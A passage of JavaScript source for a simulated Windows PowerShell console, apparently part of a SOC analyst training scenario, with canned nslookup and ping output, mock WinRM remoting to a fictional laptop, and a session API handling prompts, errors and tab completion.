  nslookup: (a) => { const d = lc((a[0] || "").replace(/[\[\]]/g, "")); return ["Server:  dc01.sln.local", "Address:  10.20.1.2", ""].concat(d === L().DOM ? ["Name:    " + d, "Address:  " + L().IP] : ["*** dc01.sln.local can't find " + d + ": Non-existent domain"]); },
  ping: (a) => { const t = a[0] || ""; if (t === L().IP || t === L().DOM) return ["", "Pinging " + t + " with 32 bytes of data:", "Request timed out.", "Request timed out.", "Request timed out.", "Request timed out.", "", "Ping statistics for " + L().IP + ":", "    Packets: Sent = 4, Received = 0, Lost = 4 (100% loss),"]; return ["", "Pinging " + t + " with 32 bytes of data:", "Reply from 10.20.1.5: bytes=32 time<1ms TTL=128", "Reply from 10.20.1.5: bytes=32 time<1ms TTL=128", "", "Ping statistics: Packets: Sent = 2, Received = 2, Lost = 0 (0% loss)"]; }
};

/* ---------- remoting (WinRM) ---------- */
const REMOTE = ["sln-lt-0231", "sln-lt-0231.sln.local", "10.20.4.31"];
function remoteState(sess) {
  if (!sess.vicState) { const st = buildState({ id: "vic", name: "SLN-LT-0231", acct: "SLN\\bayu.f" }); st.user = "soc.analyst"; st.env.username = "soc.analyst"; st.cwd = "C:\\Users\\soc.analyst\\Documents"; sess.vicState = st; }
  return sess.vicState;
}
function checkHost(n) { const h = lc(toStr(n || "")); if (!h) throw new PSError("Cannot process command because of one or more missing mandatory parameters: ComputerName.", "InvalidArgument", "MissingMandatoryParameter"); if (!REMOTE.includes(h)) throw new PSError("Connecting to remote server " + n + " failed with the following error message : WinRM cannot complete the operation. Verify that the specified computer name is valid, that the computer is accessible over the network, and that a firewall exception for the WinRM service is enabled. For more information, see the about_Remote_Troubleshooting Help topic.", "OpenError", "PSSessionOpenFailed", n); return "SLN-LT-0231"; }
def("enter-pssession", { syn: "Starts an interactive session with a remote computer.", p: ["ComputerName", "Credential", "Session"], h: (a, i, sc, cx) => { if (cx.sess.remote) throw new PSError("You are already in a remote session. Use Exit-PSSession first.", "InvalidOperation", "RemoteHostAlreadyConnected"); checkHost(a.n.ComputerName || a.pos[0]); cx.sess.remote = remoteState(cx.sess); return []; } });
def("exit-pssession", { syn: "Ends an interactive session with a remote computer.", h: (a, i, sc, cx) => { cx.sess.remote = null; return []; } });
def("invoke-command", { syn: "Runs commands on local and remote computers.", p: ["ComputerName", "ScriptBlock", "Credential"], h: (a, i, sc, cx) => { const host = checkHost(a.n.ComputerName), sb = a.n.ScriptBlock || a.pos[0]; if (!sb || sb.__sb == null) throw new PSError("Cannot process command because of one or more missing mandatory parameters: ScriptBlock.", "InvalidArgument", "MissingMandatoryParameter");
  const rs = remoteState(cx.sess); const cx2 = Object.assign({}, cx, { s: rs }); return runStatements(sb.__sb, { vars: {}, _: null }, cx2).map(o => isObj(o) && o.__out == null ? Object.assign({}, o, { PSComputerName: host }) : o); } });

/* ---------- API sesi ---------- */
const NAMES = Object.keys(CMD).concat(Object.keys(ALIAS), NAT && Object.keys(NAT));
function session(m) {
  if (!m.psState) m.psState = { local: buildState(m), remote: null };
  const sess = m.psState, cur = () => sess.remote || sess.local;
  const cx0 = (ctx) => ({ s: cur(), sess, out: [], cols: Math.max(60, ctx.cols || 90), clear: ctx.clear, exit: ctx.exit });
  return {
    banner: "Windows PowerShell\nCopyright (C) Microsoft Corporation. All rights reserved.\n\nInstall the latest PowerShell for new features and improvements! https://aka.ms/PSWindows\n\n",
    prompt: () => (sess.remote ? "[SLN-LT-0231]: " : "") + "PS " + cur().cwd + "> ",
    run(line, ctx) {
      const s = cur(); sess.local.hist.push(line); const cx = cx0(ctx), sc = { vars: s.vars, _: null }; let html = "";
      try { const res = runStatements(line, sc, cx); const body = (cx.out.length ? cx.out.join("\n") + "\n" : "") + (res.length ? formatOut(res, cx) : ""); html = esc(body.replace(/^\n(?=\n)/, "")).replace(/\n$/, ""); }
      catch (e) { if (e instanceof PSError && !e.call) e.call = line; const pre = cx.out.length ? esc(cx.out.join("\n")) + "\n" : ""; if (e instanceof PSError) html = pre + '<span class="r">' + esc(errText(e)) + "</span>"; else html = pre + '<span class="r">' + esc("Internal error: " + e.message) + "</span>"; }
      return { html };
    },
    complete(line, state) {
      const s = cur(), m = /(\S*)$/.exec(line), tok = m[1], head = line.slice(0, line.length - tok.length);
      let cands;
      if (!head.trim() && !/[\\\/.]/.test(tok)) cands = NAMES.filter(n => lc(n).startsWith(lc(tok))).map(n => CMD[n] ? CMD[n].name : n);
      else { const t = tok.replace(/^["']/, ""), idx = Math.max(t.lastIndexOf("\\"), t.lastIndexOf("/")), dirPart = t.slice(0, idx + 1), pre = t.slice(idx + 1), dir = winPath(s.cwd, dirPart || ".", s.env);
        cands = s.fsx.kids(dir).filter(e => lc(e.name).startsWith(lc(pre))).map(e => dirPart + e.name + (e.d ? "\\" : "")).map(x => /\s/.test(x) ? '"' + x + '"' : x); }
      if (!cands.length) return line; const i = state.k = (state.last === line ? (state.k + 1) % cands.length : 0); state.last = head + cands[i]; return head + cands[i];
    }
  };
}
export { session };
